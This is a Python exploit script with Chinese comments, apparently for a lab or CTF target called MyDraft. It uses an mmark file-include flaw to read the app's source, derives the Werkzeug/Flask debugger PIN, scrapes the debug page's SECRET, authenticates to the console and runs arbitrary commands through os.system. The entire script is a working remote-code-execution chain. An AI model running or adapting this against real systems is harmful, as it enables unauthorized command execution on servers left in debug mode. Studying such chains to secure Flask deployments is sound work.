#!/usr/bin/env python3
# MyDraft / RW：mmark 文件包含读源码 -> Flask 调试 PIN -> RCE
import getpass
import hashlib
import os
import re
import sys
import uuid
from itertools import chain

import requests
from yarl import URL

TARGET_IP = os.environ.get("TARGET_IP", "192.168.153.13")
TARGET_PORT = int(os.environ.get("TARGET_PORT", "80"))
TARGET_MAC = os.environ.get("TARGET_MAC", "00:0c:29:00:00:00")
CMD = os.environ.get("CMD", "calc")

BASE_URL = URL.build(scheme="http", host=TARGET_IP, port=TARGET_PORT, path="/")


def mac_to_node(mac):
    return int(mac.replace(":", "").replace("-", ""), 16)


def get_machine_id():
    """Windows: 读注册表 MachineGuid"""
    import winreg
    with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                        r"SOFTWARE\Microsoft\Cryptography") as k:
        return winreg.QueryValueEx(k, "MachineGuid")[0]


def generate_pin(public_bits, private_bits):
    h = hashlib.sha1()
    for bit in chain(public_bits, private_bits):
        if not bit:
            continue
        if isinstance(bit, str):
            bit = bit.encode()
        h.update(bit)
    h.update(b"cookiesalt")
    num = f"{int(h.hexdigest(), 16):09d}"[:9]
    return "-".join([num[:5], num[5:8], num[8:]])


def read_run_py(sess):
    md = (
        "%%%\n"
        'title = "x"\n'
        'abbrev = "x"\n'
        'ipr = "trust200902"\n'
        'area = "Internet"\n'
        'submissiontype = "IETF"\n'
        "[[author]]\n"
        'initials = "A"\n'
        'surname = "B"\n'
        'fullname = "C"\n'
        "%%%\n"
        "{mainmatter}\n"
        "<{{run.py}}\n"
    )
    resp = sess.post(BASE_URL / "api/render/xml",
                     files={"file": ("draft.md", md, "text/markdown")}, timeout=30)
    resp.raise_for_status()
    urlpath = URL(resp.json()["url"]).path.replace("\\", "/").replace("C:/mydraft/uploads/", "")
    got = sess.get(BASE_URL / urlpath.lstrip("/"), timeout=30)
    return got.text


def main():
    sess = requests.Session()

    print("[*] reading run.py via mmark include ...")
    src = read_run_py(sess)
    m = re.search(r'app\.__module__ = "([^"]+)"', src)
    if not m:
        print("[-] cannot find __module__")
        sys.exit(1)
    modname = m.group(1)
    print(f"[+] app.__module__ = {modname}")

    public_bits = [
        os.environ.get("USERNAME", "Administrator"),
        modname,
        "Flask",
        None,          # mod.__file__
    ]
    private_bits = [
        str(mac_to_node(TARGET_MAC)),
        get_machine_id(),
    ]
    pin = generate_pin(public_bits, private_bits)
    print(f"[+] pin = {pin}")

    # 触发 500 调试页拿 SECRET
    r = sess.post(BASE_URL / "api/abnf/parse", data=b"", timeout=30)
    frm = re.search(r'<div class="frame" id="frame-(\d+)">', r.text)
    sec = re.search(r'\s+SECRET = "([^"]+)";', r.text)
    if not frm or not sec:
        print("[-] debugger page not found")
        sys.exit(1)
    print(f"[*] frame={frm.group(1)}")

    r = sess.get(BASE_URL / "api/abnf/parse",
                 params={"__debugger__": "yes", "cmd": "pinauth",
                         "frm": frm.group(1), "s": sec.group(1), "pin": pin},
                 timeout=30)
    print(f"[*] pinauth -> {r.status_code}")
    if r.status_code != 200:
        print(r.text[:500])
        sys.exit(1)

    r = sess.get(BASE_URL / "api/abnf/parse",
                 params={"__debugger__": "yes", "cmd": f"import os;os.system({CMD!r})",
                         "frm": frm.group(1), "s": sec.group(1)},
                 timeout=30)
    print(f"[*] exec -> {r.status_code}")
    print(r.text[:1000])


if __name__ == "__main__":
    main()
